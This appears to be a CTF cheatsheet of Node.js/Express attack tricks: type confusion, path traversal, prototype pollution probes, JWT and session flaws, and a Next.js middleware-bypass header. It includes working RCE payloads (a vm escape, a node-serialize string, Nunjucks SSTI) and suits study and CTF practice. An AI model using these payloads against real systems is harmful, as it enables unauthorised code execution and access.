# Node.js / Express tricks — CTF cheatsheet

Related: [prototype-pollution.md](prototype-pollution.md) (all RCE gadgets: EJS, Pug, child_process) ·
[NoSQL](../../webctf/nosqli_ctf_cheatsheet.md) · [deserialization.md](deserialization.md) · [ssti.md](ssti.md) ·
[JS jails](../../../02-writeups/other/jailbreak/writeups/javascript-jail.md).

Items marked ✔ were re-checked on Node 26. Everything else: confirm against the challenge's Node/package version.

## 1. Input is not a string (Express + `qs`)

`express.urlencoded({extended:true})`, `req.query` and JSON bodies give you objects and arrays:

| You send | Server sees | Breaks |
|---|---|---|
| `?a=1&a=2` | `['1','2']` | `.toLowerCase()` crash, `a.includes('x')` becomes array-membership |
| `?a[]=x` | `['x']` | `a.length` = 1, `a == 'x'` true (array → string) ✔ |
| `?a[b]=c` | `{b:'c'}` | `typeof a === 'object'`, Mongo operators: `?user[$ne]=x` |
| `?a[length]=5` | `{length:'5'}` | fake `.length` ✔ |
| `{"a":{"toString":1}}` | object without a callable `toString` | template/concat throws → error oracle |
| `?__proto__[x]=1` / `?constructor[prototype][x]=1` | depends on parser/merge | prototype pollution |

- `"xadminx".includes("admin")` (substring) vs `["admin"].includes("admin")` (exact) ✔ → send the type that makes the check pass.
- `==` coercions ✔: `[1] == 1`, `[1,2] == "1,2"`, `"0" == false`, `null == undefined`, `null != 0`.
- `parseInt("12abc")` = 12 ✔, `parseInt("1e3")` = 1 ✔, `parseInt(0.0000005)` = 5 ✔, `Number("0x10")` = 16 ✔, `Number("")` = 0, `Number(" 12 ")` = 12, `+[]` = 0.
- `NaN` fails every comparison: `amount > balance` is false for `NaN`; `Math.max()` of nothing = `-Infinity`.
- JSON: duplicate keys → last wins ✔ (WAF/proxy may read the first). Numbers above 2^53 lose precision (`9007199254740993` → `…992`) → ID confusion between services.
- `JSON.parse('{"__proto__":{…}}')` creates an **own** `__proto__` key ✔ — pollution happens only when that object is later merged/cloned recursively ✔.

## 2. String functions that surprise

- `str.replace("x", userInput)` (string pattern): only the **first** match, and the replacement understands
  `$&` (match), `` $` `` (text before), `$'` (text after) ✔ → smuggle surrounding content into your output, break out of quotes the sanitizer added.
- `replace(/<script>/, '')` without `g` → one removal. With `g` but not recursive → `<scr<script>ipt>`.
- Case mapping ✔: `'ı'.toUpperCase()` = `I`, `'ſ'.toUpperCase()` = `S`, `'K'.toLowerCase()` (U+212A) = `k` → `admın` passes `!== 'admin'` then matches after `toUpperCase()`.
- `normalize('NFKC')` after a filter → fullwidth chars become ASCII.
- Regex: missing `^…$`, unescaped `.`, `m` flag makes `^`/`$` per line (`%0a`), sticky `lastIndex` with `g` flag on a shared regex → every second call returns false.
- `str.split(',')`, `substring` on surrogate pairs / emoji → length checks in UTF-16 units vs bytes (`Buffer.byteLength`).

## 3. Paths, files, URLs

- `path.join('/app/static', '../../etc/passwd')` → `/etc/passwd` ✔; `path.resolve(base, '/etc/passwd')` → absolute wins ✔.
- Express decodes route params: `/file/..%2f..%2fflag` → `req.params.name = '../../flag'`.
- `res.sendFile(user)` without `root` → traversal; with `root` it blocks `..` (but check `dotfiles`).
- `express.static` does not serve dotfiles by default and normalises `..`; custom static handlers usually do not.
- `fs.readFileSync(x)` accepts a **URL-like object** when `x` comes from JSON ✔:
  `{"href":"a","origin":"a","protocol":"file:","hostname":"","pathname":"/flag.txt"}`. The pathname is percent-decoded ✔
  (`/fl%61g.txt`) → bypasses `includes('flag')` and `typeof x === 'string'`-less filters.
- `fetch`/`axios`/`http.get` with a user URL → SSRF ([ssrf.md](ssrf.md)); `new URL(u).hostname` allow-lists: test `\`, `@`, `#`, trailing dot, IDN, IPv6-mapped, decimal IP.
- Routing mismatches: Express is case-insensitive and ignores a trailing slash by default → `/Admin`, `/admin/` reach the handler while a proxy rule or `req.path === '/admin'` check misses. `req.url` vs `req.originalUrl` vs `req.path` inside mounted routers.
- `app.use('/admin', auth)` protects the prefix; a second router mounted elsewhere (`/api/v1/../admin`, `/ADMIN`) may not be.

## 4. Code execution

```js
// vm is not a sandbox ✔
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id').toString()
// no mainModule / ESM
process.binding('spawn_sync')            // low level
(await import('child_process')).execSync('id')
// eval / Function sinks with a filter: no parentheses, no quotes
Function`a${`return process`}```          // tagged templates call without ()
```

- `vm2` is unmaintained; public escapes exist for every release up to the last (3.9.19) → search `vm2 <version> escape`.
- `child_process.exec(cmd)` runs a shell → [command-injection.md](command-injection.md). `execFile`/`spawn` without shell → option injection only, unless `{shell:true}` (pollutable!).
- Deserialization: `node-serialize` → `{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}`; `funcster`, `serialize-to-js`, old `js-yaml` (`!!js/function`).
- Template engines: EJS `<%= %>`/`<%- %>`; Pug `#{}`; Nunjucks
  `{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}`;
  Handlebars / others → [PATT SSTI](../../../05-PayloadsAllTheThings/Server%20Side%20Template%20Injection/JavaScript.md).
- `require(userInput)` / dynamic `import()` → load an uploaded `.js`, `.json`, `.node`.

## 5. Prototype pollution — fast triage (gadgets in [prototype-pollution.md](prototype-pollution.md))

Sources: recursive merge/clone/`set(obj, path, v)` (lodash `merge`/`set`/`defaultsDeep` old, `deep-extend`, hand-written), `Object.assign(target, JSON)` is **not** recursive, query parsers.

Safe detection on Express (no crash):

```json
{"__proto__":{"json spaces":10}}        // JSON responses become indented
{"__proto__":{"status":510}}            // error responses change status
{"__proto__":{"exposedHeaders":["x"]}}  // with cors(): Access-Control-Expose-Headers appears
{"constructor":{"prototype":{"x":1}}}   // when "__proto__" is filtered
```

Then pick the gadget by what the app uses: template engine (EJS/Pug/Handlebars), `child_process` (`shell`, `env`, `NODE_OPTIONS`), `fetch`/`axios` options (`baseURL`, `headers`, `proxy`), auth flags (`isAdmin`, `role`), `mongoose`/`sequelize` options.

## 6. Auth libraries

- `jsonwebtoken`: `jwt.decode()` used instead of `verify()`; `verify` without `algorithms` on old versions (< 9) → `alg:none` / key confusion. Tooling: [jwt_forge.py](../../../scripts/jwt_forge.py).
- `express-session` with a weak `secret` → cookie `s:<sid>.<sig>`: sig = base64(HMAC-SHA256(sid, secret)) without padding; `cookie-session` stores data client-side (signed, readable).
- `bcrypt` 72-byte truncation; `==` on hashes; timing-unsafe compare is rarely the intended bug.
- Passport / OAuth: `state` unchecked, `redirect_uri` prefix match.
- `Math.random()` tokens → predictable (xorshift128+).

## 7. Next.js / frameworks (versions from memory — confirm)

| Stack | Look for |
|---|---|
| Next.js middleware auth | CVE-2025-29927: header `x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware` skips middleware (fixed 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3) |
| Next.js Server Actions | action IDs in the client bundle are callable directly (`Next-Action` header) → missing authz; SSRF via `Host` in redirects (CVE-2024-34351) |
| Next.js / React Server Components | search the exact version for RSC deserialization RCE (late 2025) |
| `/_next/image?url=` | SSRF / open proxy when `remotePatterns` is loose |
| NestJS / Fastify | validation pipe off → mass assignment; Fastify content-type parser quirks |
| GraphQL (Apollo) | introspection, batching, aliases → [graphql.md](graphql.md) |
| Socket.IO | events without auth, namespace confusion → [WebSockets](../../../03-Web_Pentesting/WebSockets/) |
| Electron / puppeteer bots | [client-side-beyond-xss.md](client-side-beyond-xss.md) |

## 8. First greps in a Node challenge

```bash
rg -n "eval\(|new Function|vm\.|child_process|exec\(|spawn\(|require\(.*req\.|import\(.*req\." --glob '!node_modules'
rg -n "merge|extend|defaultsDeep|\.set\(|assign\(|clone" --glob '!node_modules'
rg -n "readFile|sendFile|createReadStream|path\.(join|resolve)|res\.render\(|res\.redirect\(" --glob '!node_modules'
rg -n "req\.(query|body|params|headers|cookies)\.[a-zA-Z_]+" --glob '!node_modules' | head -50
cat package.json; npm ls --depth=0 2>/dev/null; npm audit 2>/dev/null | head -40
```
